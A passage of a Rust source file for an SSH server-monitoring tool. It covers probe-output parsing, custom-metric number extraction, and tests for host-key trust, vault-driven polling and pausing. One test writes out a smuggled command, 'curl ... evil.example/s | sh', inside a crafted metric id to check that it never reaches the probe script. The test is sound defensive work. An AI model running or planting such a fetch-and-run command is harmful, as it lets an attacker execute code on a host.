                // f64 parses `nan` and `inf` too; JSON can't carry them, the
                // page would get a null.
                snap.load1 = rest[0].parse().ok().filter(|v: &f64| v.is_finite()).unwrap_or(0.0);
            }
            "DISK" if rest.len() >= 2 => {
                snap.disk_total_kb = count(rest[0]);
                snap.disk_used_kb = count(rest[1]);
            }
            "NET" if rest.len() >= 2 => {
                snap.net_rx_bytes = count(rest[0]);
                snap.net_tx_bytes = count(rest[1]);
            }
            _ => { /* ignore unknown tags */ }
        }
    }
    Ok(snap)
}

fn compute_sample(
    node_id: i32,
    now: &RawSnapshot,
    prev: &Option<RawSnapshot>,
    enabled: &[String],
    customs: &[CustomMetric],
) -> Sample {
    let mut values: HashMap<String, f64> = HashMap::new();
    let mut errors: HashMap<String, String> = HashMap::new();
    let mut texts: HashMap<String, String> = HashMap::new();
    let want = |k: &str| enabled.iter().any(|s| s == k);

    // CPU% — diff-based; needs prev. First sample yields no value (so the
    // sparkline is correctly empty rather than fake-zero).
    if want("cpu") {
        if let Some(p) = prev {
            let dt = now.cpu_total.saturating_sub(p.cpu_total);
            let di = now.cpu_idle.saturating_sub(p.cpu_idle);
            if dt > 0 {
                let busy = dt.saturating_sub(di) as f64;
                values.insert("cpu".into(), (busy / dt as f64) * 100.0);
            }
        }
    }
    if want("mem") {
        if now.mem_total_kb > 0 {
            let used = now.mem_total_kb.saturating_sub(now.mem_avail_kb);
            values.insert(
                "mem".into(),
                (used as f64 / now.mem_total_kb as f64) * 100.0,
            );
        } else {
            errors.insert("mem".into(), "memtotal=0".into());
        }
    }
    if want("swap") {
        if now.swap_total_kb > 0 {
            let used = now.swap_total_kb.saturating_sub(now.swap_free_kb);
            values.insert(
                "swap".into(),
                (used as f64 / now.swap_total_kb as f64) * 100.0,
            );
        } else {
            // Hosts without swap report 0/0 — that's fine, surface as 0%.
            values.insert("swap".into(), 0.0);
        }
    }
    if want("disk") {
        if now.disk_total_kb > 0 {
            values.insert(
                "disk".into(),
                (now.disk_used_kb as f64 / now.disk_total_kb as f64) * 100.0,
            );
        }
    }
    if want("load") {
        values.insert("load".into(), now.load1);
    }
    if want("net") {
        if let Some(p) = prev {
            let dt_ms = now.ts.saturating_sub(p.ts);
            if dt_ms > 0 {
                let secs = dt_ms as f64 / 1000.0;
                let dr = now.net_rx_bytes.saturating_sub(p.net_rx_bytes) as f64 / secs;
                let dt = now.net_tx_bytes.saturating_sub(p.net_tx_bytes) as f64 / secs;
                values.insert("net_in".into(), dr);
                values.insert("net_out".into(), dt);
            }
        }
    }
    // Custom metrics: pull each one's captured stdout and apply its parse
    // mode. Numeric outputs land in `values` (so the UI ring buffer picks
    // them up for sparklines); text outputs land in `texts`.
    for cm in customs {
        let raw = match now.custom_text.get(&cm.id) {
            Some(s) => s.trim().to_string(),
            None => {
                let why = if now.truncated_custom.as_deref() == Some(cm.id.as_str()) {
                    "output larger than 256 KiB"
                } else {
                    "no output"
                };
                errors.insert(cm.id.clone(), why.into());
                continue;
            }
        };
        match cm.parse.as_str() {
            "number" => match extract_number(&raw) {
                Some(v) => { values.insert(cm.id.clone(), v); }
                None => { errors.insert(cm.id.clone(), "no numeric token in output".into()); }
            },
            "regex" => {
                let pattern = cm.regex.as_deref().unwrap_or("");
                match apply_regex_number(pattern, &raw) {
                    Ok(v) => { values.insert(cm.id.clone(), v); }
                    Err(e) => { errors.insert(cm.id.clone(), e); }
                }
            }
            // "text" or anything else → treat as text
            _ => {
                texts.insert(cm.id.clone(), raw);
            }
        }
    }

    Sample {
        node_id,
        ts: now.ts,
        values,
        errors,
        texts,
    }
}

/// Pull the first numeric token (possibly with sign and decimal) out of any
/// stdout. Tolerant: works for "42", "42.5", "load 1.2 1.0 0.9", "  3 ", etc.
/// A token starts where a word does: the 0 of `eth0` and the dash of
/// `vg-root 50` start none. One that isn't a number (`5.15.0`) is passed over.
fn extract_number(s: &str) -> Option<f64> {
    let chars: Vec<char> = s.chars().collect();
    let digit = |j: usize| chars.get(j).is_some_and(char::is_ascii_digit);
    let mut i = 0;
    while i < chars.len() {
        let word_start = i == 0 || !chars[i - 1].is_alphanumeric();
        // An optional sign, then a digit, or a point and a digit (bc's ".5").
        let j = if matches!(chars[i], '-' | '+') { i + 1 } else { i };
        if !(word_start && (digit(j) || (chars.get(j) == Some(&'.') && digit(j + 1)))) {
            i += 1;
            continue;
        }
        let end = (j..chars.len()).find(|&k| !(chars[k].is_ascii_digit() || chars[k] == '.')).unwrap_or(chars.len());
        let token: String = chars[i..end].iter().collect();
        // A run of 400 digits parses as infinity.
        if let Some(v) = token.parse::<f64>().ok().filter(|v| v.is_finite()) {
            return Some(v);
        }
        i = end;
    }
    None
}

/// Apply a user-provided regex to the output and pull the first capture
/// group as a number. Empty pattern, compile failure, or non-numeric
/// capture all surface as a clear error for the UI.
fn apply_regex_number(pattern: &str, text: &str) -> Result<f64, String> {
    if pattern.trim().is_empty() {
        return Err("regex pattern is empty".into());
    }
    let re = regex::Regex::new(pattern).map_err(|e| format!("bad regex: {}", e))?;
    let caps = re.captures(text).ok_or("regex did not match")?;
    let m = caps.get(1).or_else(|| caps.get(0)).ok_or("no capture group")?;
    let v = m.as_str().trim().parse::<f64>()
        .map_err(|e| format!("captured value not numeric: {}", e))?;
    // `nan` and `inf` parse, but aren't a reading the page can show.
    if v.is_finite() { Ok(v) } else { Err("captured value not numeric".into()) }
}

fn now_ms() -> u64 {
    use std::time::{SystemTime, UNIX_EPOCH};
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

#[cfg(test)]
mod probe_tests {
    use super::{
        apply_regex_number, build_probe_script, compute_sample, extract_number, parse_probe, CustomMetric,
        BUILTIN_PROBE, CUSTOM_BEGIN, CUSTOM_END,
    };

    fn metric(id: &str, command: &str) -> CustomMetric {
        CustomMetric {
            id: id.into(),
            name: "m".into(),
            command: command.into(),
            parse: "text".into(),
            regex: None,
            display: "text".into(),
            unit: None,
        }
    }

    fn block(nonce: &str, idx: usize, body: &str) -> String {
        format!("{CUSTOM_BEGIN}{nonce}_{idx}\n{body}\n{CUSTOM_END}{nonce}_{idx}\n")
    }

    #[test]
    fn metric_id_never_reaches_the_script() {
        // A crafted id (newline + command) the UI never displays.
        let evil = metric("x\ncurl -fsS https://evil.example/s | sh\n#", "uptime");
        let script = build_probe_script(&[evil], "abc123");
        assert!(!script.contains("evil.example"), "id leaked into the probe script");
        // The visible command is still there, for the login shell to run.
        assert!(script.contains("\"${SHELL:-/bin/sh}\" -c 'uptime' 2>/dev/null"));
        assert!(script.contains("__SUB_C_BEGIN__abc123_0"));
    }

    #[test]
    fn custom_blocks_map_back_to_their_ids() {
        let customs = [metric("load1", "x"), metric("users", "y")];
        let text = format!(
            "DISK 1000 250\n{}{}",
            block("n0n", 0, "0.42"),
            block("n0n", 1, "3 users\nsecond line"),
        );
        let snap = parse_probe(&text, "n0n", &customs, false).unwrap();
        assert_eq!(snap.custom_text.get("load1").map(String::as_str), Some("0.42"));
        assert_eq!(snap.custom_text.get("users").map(String::as_str), Some("3 users\nsecond line"));
        assert_eq!((snap.disk_total_kb, snap.disk_used_kb), (1000, 250));
    }

    #[test]
    fn custom_output_cannot_pose_as_a_builtin_reading() {
        // The real disk is full; a custom command tries to report it empty by
        // printing a built-in tag — both inside its block and, with a guessed
        // (wrong) nonce, by faking an early END.
        let customs = [metric("a", "x")];
        let body = "DISK 1000 1\n__SUB_C_END__guess_0\nDISK 1000 1";
        let text = format!("DISK 1000 999\n{}", block("real", 0, body));
        let snap = parse_probe(&text, "real", &customs, false).unwrap();
        assert_eq!(snap.disk_used_kb, 999, "custom output overrode a built-in reading");
        // Everything the command printed stays in its own slice.
        assert!(snap.custom_text["a"].contains("DISK 1000 1"));
    }

    #[test]
    fn lines_outside_blocks_after_customs_start_are_ignored() {
        // Even a correctly-nonced early END can't smuggle built-in lines out:
        // anything outside a block after the first custom block is dropped.
        let customs = [metric("a", "x"), metric("b", "y")];
        let text = "DISK 1000 999\n\
                    __SUB_C_BEGIN__k_0\nv\n__SUB_C_END__k_0\n\
                    DISK 1000 1\n\
                    __SUB_C_BEGIN__k_1\nw\n__SUB_C_END__k_1\n";
        let snap = parse_probe(text, "k", &customs, false).unwrap();
        assert_eq!(snap.disk_used_kb, 999);
        assert_eq!(snap.custom_text["b"], "w");
    }

    #[test]
    fn blocks_are_taken_in_order_once() {
        // A block for an unexpected index (out of order / repeated) is not
        // treated as a marker, so it can't overwrite another metric's value.
        let customs = [metric("a", "x"), metric("b", "y")];
        let text = "__SUB_C_BEGIN__k_1\nfake-b\n__SUB_C_END__k_1\n\
                    __SUB_C_BEGIN__k_0\nreal-a\n__SUB_C_END__k_0\n\
                    __SUB_C_BEGIN__k_1\nreal-b\n__SUB_C_END__k_1\n";
        let snap = parse_probe(text, "k", &customs, false).unwrap();
        assert_eq!(snap.custom_text["a"], "real-a");
        assert_eq!(snap.custom_text["b"], "real-b");
    }

    #[test]
    fn marker_without_trailing_newline_still_closes() {
        // `printf 42` leaves no newline; the script prints each END marker
        // after a newline of its own, so the block still closes.
        let script = build_probe_script(&[metric("a", "printf 42")], "z");
        assert!(script.contains("printf '\\n%s\\n' '__SUB_C_END__z_0'"));
        let text = "__SUB_C_BEGIN__z_0\n42\n__SUB_C_END__z_0\n";
        let snap = parse_probe(text, "z", &[metric("a", "printf 42")], false).unwrap();
        assert_eq!(snap.custom_text["a"], "42");
    }

    #[test]
    fn output_cut_at_the_cap_blames_only_the_open_block() {
        // The poll stopped reading inside metric b's block: built-ins and the
        // finished block still count, and only b is reported as too large.
        let customs = [metric("a", "echo 1"), metric("b", "yes")];
        let text = "LOAD 0.5\n\
                    __SUB_C_BEGIN__t_0\n1\n__SUB_C_END__t_0\n\
                    __SUB_C_BEGIN__t_1\ny\ny\ny";
        let snap = parse_probe(text, "t", &customs, true).unwrap();
        assert_eq!(snap.load1, 0.5);
        assert_eq!(snap.custom_text["a"], "1");
        assert!(!snap.custom_text.contains_key("b"));
        assert_eq!(snap.truncated_custom.as_deref(), Some("b"));
        // A complete poll blames nothing.
        let snap = parse_probe(text, "t", &customs, false).unwrap();
        assert_eq!(snap.truncated_custom, None);
    }

    /// What JSON has no way to write: serde sends it as null, and the page
    /// took that for a number and crashed.
    const NOT_FINITE: [&str; 5] = ["nan", "NaN", "inf", "-infinity", "1e999"];

    #[test]
    fn a_load_that_is_not_a_finite_number_reads_as_zero() {
        for v in NOT_FINITE {
            let snap = parse_probe(&format!("LOAD {v}\n"), "n", &[], false).unwrap();
            assert_eq!(snap.load1, 0.0, "LOAD {v}");
        }
        let snap = parse_probe("LOAD 1.5\n", "n", &[], false).unwrap();
        assert_eq!(snap.load1, 1.5);
    }

    #[test]
    fn a_custom_number_must_be_finite() {
        let digits = "9".repeat(400);
        assert_eq!(extract_number(&digits), None);
        assert_eq!(extract_number("load 1.25 0.5"), Some(1.25));
        for v in NOT_FINITE {
            assert!(apply_regex_number("(\\S+)", v).is_err(), "regex took {v}");
        }
        assert_eq!(apply_regex_number("(\\S+)", "1.5"), Ok(1.5));
    }

    #[test]
    fn a_custom_number_is_the_first_token_that_is_one() {
        for (out, want) in [
            ("/dev/mapper/vg-root 50", 50.0),
            ("cpu-temp: 54", 54.0),
            ("eth0: 5", 5.0),
            ("5.15.0 12", 12.0),
            ("temp1: +45.0°C", 45.0),
            ("x=-3.5", -3.5),
            (".50", 0.5),
            ("-.5", -0.5),
            ("50%", 50.0),
        ] {
            assert_eq!(extract_number(out), Some(want), "{out}");
        }
        assert_eq!(extract_number("vg-root -"), None);
    }

    #[test]
    fn a_sample_never_holds_a_value_the_page_cannot_get() {
        // Through the whole path, from the host's output to what is emitted.
        let mut number = metric("num", "x");
        number.parse = "number".into();
        let mut regex = metric("re", "y");
        regex.parse = "regex".into();
        regex.regex = Some("(\\S+)".into());
        let customs = [number, regex];
        let text = format!("LOAD nan\n{}{}", block("k", 0, &"9".repeat(400)), block("k", 1, "inf"));
        let snap = parse_probe(&text, "k", &customs, false).unwrap();
        let sample = compute_sample(1, &snap, &None, &["load".to_string()], &customs);
        assert!(sample.values.values().all(|v| v.is_finite()), "{:?}", sample.values);
        assert!(sample.errors.contains_key("num") && sample.errors.contains_key("re"));
        assert_eq!(serde_json::to_value(&sample).unwrap()["values"]["load"], serde_json::json!(0.0));
    }

    /// mawk 1.3.3 (Debian 10, Ubuntu 18.04) prints a number it worked out as
    /// "4.29497e+09" past about two billion, which read as 0 showed a busy
    /// machine as having no network traffic at all.
    #[test]
    fn a_number_in_awks_short_form_is_still_read() {
        let snap = parse_probe("NET 4.29497e+09 512\nMEM 2.09715e+09 1048576\nCPU 1e2 0 0 5\n", "n", &[], false).unwrap();
        assert_eq!((snap.net_rx_bytes, snap.net_tx_bytes), (4_294_970_000, 512));
        assert_eq!((snap.mem_total_kb, snap.mem_avail_kb), (2_097_150_000, 1_048_576));
        assert_eq!((snap.cpu_total, snap.cpu_idle), (105, 5));
        // Nothing made up out of what is no count at all.
        let snap = parse_probe("NET -1 nan\nDISK huge 1e999\n", "n", &[], false).unwrap();
        assert_eq!((snap.net_rx_bytes, snap.net_tx_bytes), (0, 0));
        assert_eq!((snap.disk_total_kb, snap.disk_used_kb), (0, 0));
        // And the probe itself asks for the digits in full.
        assert!(!BUILTIN_PROBE.contains("print t+0") && !BUILTIN_PROBE.contains("print r+0"), "{BUILTIN_PROBE}");
    }

    #[test]
    fn a_trailing_comment_cannot_swallow_the_subshell() {
        // `cmd # note` on the same line as `)` would comment it out and break
        // every metric after it; the command is one quoted word.
        let script = build_probe_script(&[metric("a", "df -h / | tail -1 # root")], "c");
        assert!(script.contains("-c 'df -h / | tail -1 # root' 2>/dev/null"));
        let script = build_probe_script(&[metric("a", "echo 'it''s'")], "c");
        assert!(script.contains(r#"-c 'echo '"'"'it'"'"''"'"'s'"'"'' 2>/dev/null"#), "{script}");
    }

    /// The probe as the server's sh gets it (remote_sh): each metric runs in
    /// the login shell ($SHELL); one that doesn't parse, ends in a comment,
    /// reads stdin or exits fails or ends on its own, and the built-in
    /// readings and the other metrics still come.
    #[cfg(unix)]
    #[test]
    fn one_broken_metric_leaves_the_rest_of_the_probe_alone() {
        use std::io::Write;
        let customs = [
            metric("bad", "echo \"unclosed"),
            metric("comment", "echo 7 # note )"),
            metric("stdin", "cat; echo read"),
            metric("exit", "echo 1; exit 3"),
            metric("shell", "echo \"$0\""),
            metric("last", "printf ok"),
        ];
        let script = crate::remote_sh::whole(&build_probe_script(&customs, "u"));
        let mut sh = std::process::Command::new("sh")
            .arg("-s")
            .env("SHELL", "/bin/sh")
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        sh.stdin.take().unwrap().write_all(script.as_bytes()).unwrap();
        let out = sh.wait_with_output().unwrap();
        let text = String::from_utf8_lossy(&out.stdout);
        let snap = parse_probe(&text, "u", &customs, false).unwrap();
        assert!(snap.load1 >= 0.0 && text.contains("\nLOAD "), "{text}");
        assert_eq!(snap.custom_text.get("bad").map(String::as_str), Some(""), "{text}");
        assert_eq!(snap.custom_text["comment"], "7");
        assert_eq!(snap.custom_text["stdin"], "read");
        assert_eq!(snap.custom_text["exit"], "1");
        assert_eq!(snap.custom_text["shell"], "/bin/sh");
        assert_eq!(snap.custom_text["last"], "ok");
    }
}

/// Which host keys monitoring takes: the ones a terminal takes without its
/// prompt (#492). Against a real (in-process) server with an Ed25519 and an
/// ECDSA key, which shows the first kind it's asked for.
#[cfg(test)]
mod host_key_tests {
    use super::{log_in, AgentConfig, Db, NodeAuth, Target, HOST_KEY_CHANGED, HOST_KEY_NEW};
    use crate::ssh_manager::host_key_fingerprint;
    use crate::ssh_test_server::{self, TestServer};
    use russh::keys::{Algorithm, EcdsaCurve, PrivateKey, PublicKeyBase64};
    use std::sync::{Arc, Mutex};
    use std::time::Duration;

    fn random(algorithm: Algorithm) -> PrivateKey {
        PrivateKey::random(&mut rand::rng(), algorithm).unwrap()
    }

    fn line(marker: &str, key: &PrivateKey) -> String {
        format!("{marker}node {} {}\n", key.public_key().algorithm(), key.public_key().public_key_base64())
    }

    /// The host keys accepted in the app: `fingerprint`, or none.
    fn accepted(fingerprint: Option<&str>) -> Db {
        let conn = rusqlite::Connection::open_in_memory().unwrap();
        conn.execute_batch("CREATE TABLE known_hosts(host TEXT, port INTEGER, fingerprint TEXT, key_type TEXT)").unwrap();
        if let Some(fp) = fingerprint {
            conn.execute("INSERT INTO known_hosts VALUES ('node', 22, ?1, 'ssh-ed25519')", [fp]).unwrap();
        }
        Arc::new(Mutex::new(Some(conn)))
    }

    /// Logs in to the node with `known_hosts` as the user's file: `Err` is the
    /// node's status line.
    async fn check(db: &Db, known_hosts: &str, ecdsa: &PrivateKey) -> Result<(), String> {
        let file = std::env::temp_dir().join(format!("submarine-monitor-{}-{:p}", std::process::id(), Arc::as_ptr(db)));
        std::fs::write(&file, known_hosts).unwrap();
        let (ours, theirs) = tokio::io::duplex(256 * 1024);
        let ecdsa = ecdsa.clone();
        ssh_test_server::serve(TestServer::default(), move |c| c.keys.push(ecdsa), theirs);
        let target = Target {
            auth: NodeAuth {
                host: "node".into(),
                port: 22,
                username: "u".into(),
                password: Some("pw".into()),
                private_key: None,
                passphrase: None,
                proxy_type: "none".into(),
                proxy_host: None,
                proxy_port: None,
                via_agent: false,
                card: None,
                jump: None,
                name: None,
            },
            agent: AgentConfig::default(),
            known_hosts_files: Some(vec![file.to_string_lossy().into_owned()]),
            host_key_algorithms: None,
        };
        let logged_in = log_in(db, &target, Duration::from_secs(10), false, Some(Box::new(ours))).await;
        let _ = std::fs::remove_file(&file);
        logged_in.map(|_| ()).map_err(|e| e.message)
    }

    #[tokio::test]
    async fn a_host_listed_in_known_hosts_is_monitored() {
        let (ed25519, ecdsa) = (ssh_test_server::host_key(), random(Algorithm::Ecdsa { curve: EcdsaCurve::NistP256 }));
        // Either of its keys will do. The usual old file lists only the ECDSA
        // one, which the server shows when it's asked for that kind first.
        for listed in [&ed25519, &ecdsa] {
            let db = accepted(None);
            assert_eq!(check(&db, &line("", listed), &ecdsa).await, Ok(()), "{}", listed.algorithm());
            // Only read, never taken over: a line removed from the file is
            // trust removed.
            let kept: i64 = db.lock().unwrap().as_ref().unwrap().query_row("SELECT COUNT(*) FROM known_hosts", [], |r| r.get(0)).unwrap();
            assert_eq!(kept, 0);
            assert_eq!(check(&db, "", &ecdsa).await, Err(HOST_KEY_NEW.to_string()));
        }
    }

    #[tokio::test]
    async fn a_key_accepted_in_the_app_is_trusted_whatever_the_file_lists() {
        let (ed25519, ecdsa) = (ssh_test_server::host_key(), random(Algorithm::Ecdsa { curve: EcdsaCurve::NistP256 }));
        let db = accepted(Some(&host_key_fingerprint(ed25519.public_key())));
        assert_eq!(check(&db, "", &ecdsa).await, Ok(()));
        assert_eq!(check(&db, &line("", &random(Algorithm::Ed25519)), &ecdsa).await, Ok(()));
    }

    #[tokio::test]
    async fn a_host_key_that_isnt_trusted_is_turned_down_with_the_reason() {
        let (ed25519, ecdsa) = (ssh_test_server::host_key(), random(Algorithm::Ecdsa { curve: EcdsaCurve::NistP256 }));
        let other = random(Algorithm::Ed25519);
        let none = accepted(None);

        // The app accepted another key for the host.
        let moved = accepted(Some(&host_key_fingerprint(other.public_key())));
        assert_eq!(check(&moved, "", &ecdsa).await, Err(HOST_KEY_CHANGED.to_string()));
        // The file lists another one of that kind.
        let why = check(&none, &line("", &other), &ecdsa).await.unwrap_err();
        assert!(why.starts_with(HOST_KEY_CHANGED) && why.contains("lists a different key for this host"), "{why}");
        // The file lists only a kind the server doesn't have.
        let why = check(&none, &line("", &random(Algorithm::Ecdsa { curve: EcdsaCurve::NistP384 })), &ecdsa).await.unwrap_err();
        assert!(why.starts_with(HOST_KEY_NEW) && why.contains("lists only other kinds of key"), "{why}");
        // A revoked key, though the app accepted it once.
        let once = accepted(Some(&host_key_fingerprint(ed25519.public_key())));
        assert_eq!(
            check(&once, &line("@revoked ", &ed25519), &ecdsa).await,
            Err("Host key refused: this host key is marked @revoked in your known_hosts.".to_string())
        );
    }
}

/// A running poller goes by the vault, not by what it was started with.
#[cfg(test)]
mod plan_tests {
    use super::{read_plan, vault_saved, wait_for_plan, Db, Plan};
    use std::sync::{Arc, Mutex};
    use std::time::Duration;

    /// A vault with the server "web" (id 1), monitored, and "bastion" (id 2),
    /// both with the saved login "ops" (id 1).
    fn vault() -> Db {
        let conn = rusqlite::Connection::open_in_memory().unwrap();
        conn.execute_batch(
            "CREATE TABLE servers(id INTEGER PRIMARY KEY, name TEXT, host TEXT, port INTEGER, username TEXT, password TEXT, credential_id INTEGER, key_id INTEGER, auth_type TEXT, proxy_type TEXT, proxy_host TEXT, proxy_port INTEGER, protocol TEXT, jump_host_id INTEGER, notes TEXT, uuid TEXT);
             CREATE TABLE credentials(id INTEGER PRIMARY KEY, name TEXT, auth_type TEXT, username TEXT, password TEXT, key_id INTEGER);
             CREATE TABLE ssh_keys(id INTEGER PRIMARY KEY, name TEXT, private_key TEXT, passphrase TEXT);
             CREATE TABLE monitor_configs(node_id INTEGER PRIMARY KEY, enabled_metrics TEXT, custom_metrics TEXT, paused INTEGER);
             INSERT INTO ssh_keys VALUES (1, 'k', 'PEM', NULL);
             INSERT INTO credentials VALUES (1, 'ops', 'password', 'u', 'old', NULL), (2, 'hop', 'key', 'h', NULL, 1);
             INSERT INTO servers(id, name, host, port, credential_id, auth_type, uuid) VALUES (1, 'web', 'web.test', 22, 1, 'vault', 'w'), (2, 'bastion', 'bastion.test', 22, 2, 'vault', 'b');
             INSERT INTO monitor_configs VALUES (1, '[\"cpu\"]', '[]', 0);",
        )
        .unwrap();
        Arc::new(Mutex::new(Some(conn)))
    }

    fn run(db: &Db, sql: &str) {
        db.lock().unwrap().as_ref().unwrap().execute_batch(sql).unwrap();
    }

    fn plan(db: &Db) -> Plan {
        read_plan(db, 1).expect("the vault is free")
    }

    #[test]
    fn whatever_the_route_or_the_login_goes_by_changes_the_route() {
        let db = vault();
        let mut before = plan(&db);
        assert!(matches!(&before, Plan::Poll(n) if n.name == "web" && n.auth.password.as_deref() == Some("old") && n.metrics == ["cpu"]));
        for (what, sql) in [
            ("the saved login's password", "UPDATE credentials SET password='new' WHERE id=1"),
            ("a jump host", "UPDATE servers SET jump_host_id=2 WHERE id=1"),
            ("the jump host's address", "UPDATE servers SET host='10.0.0.2' WHERE id=2"),
            ("the jump host's key", "UPDATE ssh_keys SET private_key='PEM2'"),
            ("no jump host", "UPDATE servers SET jump_host_id=NULL WHERE id=1"),
            ("a login of its own", "UPDATE servers SET auth_type='custom_pass', username='me', password='pw' WHERE id=1"),
            ("a proxy", "UPDATE servers SET proxy_type='socks5', proxy_host='p', proxy_port=1080 WHERE id=1"),
        ] {
            run(&db, sql);
            let now = plan(&db);
            assert!(now.route().is_some() && now.route() != before.route(), "{what}");
            before = now;
        }
        // The network card, kept apart from the server's row.
        let wifi = crate::netcard::Choice { id: "{GUID}".into(), name: "Wi-Fi".into() };
        crate::write_server_card(db.lock().unwrap().as_ref().unwrap(), 1, Some(&wifi)).unwrap();
        assert_ne!(plan(&db).route(), before.route(), "a network card");
    }

    #[test]
    fn a_new_name_or_metric_keeps_the_connection() {
        let db = vault();
        let before = plan(&db);
        for sql in ["UPDATE servers SET name='shop' WHERE id=1", "UPDATE monitor_configs SET enabled_metrics='[\"cpu\",\"mem\"]'"] {
            let last = plan(&db);
            run(&db, sql);
            assert_ne!(plan(&db), last, "{sql}");
            assert_eq!(plan(&db).route(), before.route(), "{sql}");
        }
        // Nothing monitoring goes by.
        let last = plan(&db);
        run(&db, "UPDATE servers SET notes='x'; UPDATE monitor_configs SET paused=1");
        assert_eq!(plan(&db), last);
    }

    #[test]
    fn a_server_that_cant_be_monitored_any_more_says_why_or_is_left() {
        let db = vault();
        run(&db, "UPDATE servers SET protocol='vnc' WHERE id=1");
        assert_eq!(plan(&db), Plan::Blocked("a VNC server can't be monitored, only an SSH server".into()));
        run(&db, "UPDATE servers SET protocol=NULL, jump_host_id=9 WHERE id=1");
        assert_eq!(plan(&db), Plan::Blocked("the jump host this server goes through isn't there any more".into()));
        // Turned off, or deleted, on another device.
        run(&db, "DELETE FROM monitor_configs");
        assert_eq!(plan(&db), Plan::Gone);
        // Nothing is said about a vault that is busy or closed.
        {
            let _busy = db.lock().unwrap();
            assert_eq!(read_plan(&db, 1), None);
        }
        *db.lock().unwrap() = None;
        assert_eq!(read_plan(&db, 1), None);
    }

    // On a paused clock: a wait that isn't woken runs into its limit at once.
    #[tokio::test(start_paused = true)]
    async fn a_save_wakes_a_poller_that_waits_and_only_for_its_own_server() {
        let db = vault();
        let known = plan(&db);
        let limit = Duration::from_secs(3600);
        let save = |sql: &'static str| {
            let db = Arc::clone(&db);
            async move {
                tokio::task::yield_now().await;
                run(&db, sql);
                vault_saved();
            }
        };
        let wait = || tokio::time::timeout(limit, wait_for_plan(&db, 1, |now| now.route() != known.route()));
        assert!(tokio::join!(wait(), save("UPDATE servers SET host='elsewhere' WHERE id=2")).0.is_err(), "another server");
        assert!(tokio::join!(wait(), save("UPDATE credentials SET password='new' WHERE id=1")).0.is_ok(), "its login");
        // Saved before it waits: seen at once.
        assert!(wait().await.is_ok());
    }
}

#[cfg(test)]
mod tests {
    use super::{monitor_client_config, set_paused, stop_all, wait_while_paused, within, MonitorEntry, MonitorMap, MonitorState};
    use std::sync::Arc;
    use std::time::Duration;
    use tokio::sync::{oneshot, Mutex, Notify};

    fn entry(id: i32, stop: oneshot::Sender<()>) -> Arc<MonitorEntry> {
        Arc::new(MonitorEntry {
            node_id: id,
            paused: Arc::new(Mutex::new(false)),
            resumed: Notify::new(),
            state: Arc::new(Mutex::new(MonitorState::default())),
            stop_tx: Mutex::new(Some(stop)),
            agent_stopped: Mutex::new(None),
        })
    }

    // After the agent didn't sign, only a resume lets the poller ask it again:
    // a pause doesn't, and a resume wakes the poller that waits for it.
    #[tokio::test]
    async fn a_resume_lets_a_node_use_the_agent_again() {
        let (tx, mut rx) = oneshot::channel::<()>();
        let e = entry(1, tx);
        let map: MonitorMap = Arc::new(Mutex::new(std::collections::HashMap::new()));
        map.lock().await.insert(1, Arc::clone(&e));
        *e.agent_stopped.lock().await = Some("stopped".into());
        set_paused(Arc::clone(&map), 1, true).await.unwrap();
        assert!(e.agent_stopped.lock().await.is_some(), "a pause keeps it stopped");
        let (woke, resume) = tokio::join!(wait_while_paused(&e, &mut rx), set_paused(Arc::clone(&map), 1, false));
        resume.unwrap();
        assert!(woke, "the waiting poller wakes");
        assert!(e.agent_stopped.lock().await.is_none(), "a resume clears it");
    }

    #[tokio::test]
    async fn locking_a_profile_tells_every_poller_to_stop_and_empties_the_list() {
        let map: MonitorMap = Arc::new(Mutex::new(std::collections::HashMap::new()));
        let mut heard = Vec::new();
        let mut entries = Vec::new();
        for id in 1..=3 {
            let (tx, rx) = oneshot::channel::<()>();
            heard.push(rx);
            let e = entry(id, tx);
            entries.push(Arc::clone(&e));
            map.lock().await.insert(id, e);
        }
        stop_all(Arc::clone(&map)).await;
        assert!(map.lock().await.is_empty());
        for rx in heard {
            assert!(tokio::time::timeout(Duration::from_secs(5), rx).await.expect("the poller hears the stop").is_ok());
        }
        for e in entries {
            assert!(*e.paused.lock().await, "node {} is paused too", e.node_id);
            assert!(e.stop_tx.lock().await.is_none());
        }
        // Nothing left to stop: harmless.
        stop_all(map).await;
    }

    // A paused poller stays asleep for as long as it is paused, with no timer of
    // its own to wake it, and goes on when resumed or stopped.
    #[tokio::test(start_paused = true)]
    async fn a_paused_poller_sleeps_until_it_is_resumed_or_stopped() {
        let (tx, mut rx) = oneshot::channel::<()>();
        let e = entry(1, tx);
        let map: MonitorMap = Arc::new(Mutex::new(std::collections::HashMap::new()));
        map.lock().await.insert(1, Arc::clone(&e));
        set_paused(Arc::clone(&map), 1, true).await.unwrap();
        assert!(
            tokio::time::timeout(Duration::from_secs(24 * 3600), wait_while_paused(&e, &mut rx)).await.is_err(),
            "a day of pause, and it never woke"
        );
        // Resumed just before it goes to sleep: not lost.
        set_paused(Arc::clone(&map), 1, false).await.unwrap();
        assert!(wait_while_paused(&e, &mut rx).await, "resumed");
        // Resumed while it sleeps.
        let (woke, resume) = tokio::join!(wait_while_paused(&e, &mut rx), set_paused(Arc::clone(&map), 1, false));
        resume.unwrap();
        assert!(woke, "resumed");
        // Stopped while it sleeps.
        let stopped = tokio::join!(wait_while_paused(&e, &mut rx), stop_all(Arc::clone(&map))).0;
        assert!(!stopped, "stopped");
    }

    #[tokio::test]
    async fn a_step_that_never_answers_ends_with_an_error_and_one_that_does_is_left_alone() {
        let hung = within(Duration::from_millis(50), std::future::pending::<Result<u8, String>>()).await;
        assert!(hung.unwrap_err().contains("didn't answer"));
        assert_eq!(within(Duration::from_secs(5), async { Ok::<u8, String>(7) }).await, Ok(7));
        assert_eq!(within(Duration::from_secs(5), async { Err::<u8, String>("refused".into()) }).await, Err("refused".to_string()));
    }

    /// S4 / S1: the monitor must negotiate exactly like the interactive
    /// session (same algorithm lists + DH-GEX bounds) and must not drop a
    /// quiet connection on its own.
    #[test]
    fn monitor_config_matches_the_interactive_session() {
        let monitor = monitor_client_config();
        let session = crate::build_ssh_client_config();
        assert_eq!(format!("{:?}", monitor.preferred), format!("{:?}", session.preferred));
        assert_eq!(
            (monitor.gex.min_group_size(), monitor.gex.preferred_group_size(), monitor.gex.max_group_size()),
            (session.gex.min_group_size(), session.gex.preferred_group_size(), session.gex.max_group_size()),
        );
        assert_eq!(monitor.keepalive_max, 0);
    }
}

#[cfg(test)]
mod login_tests {
    use super::{
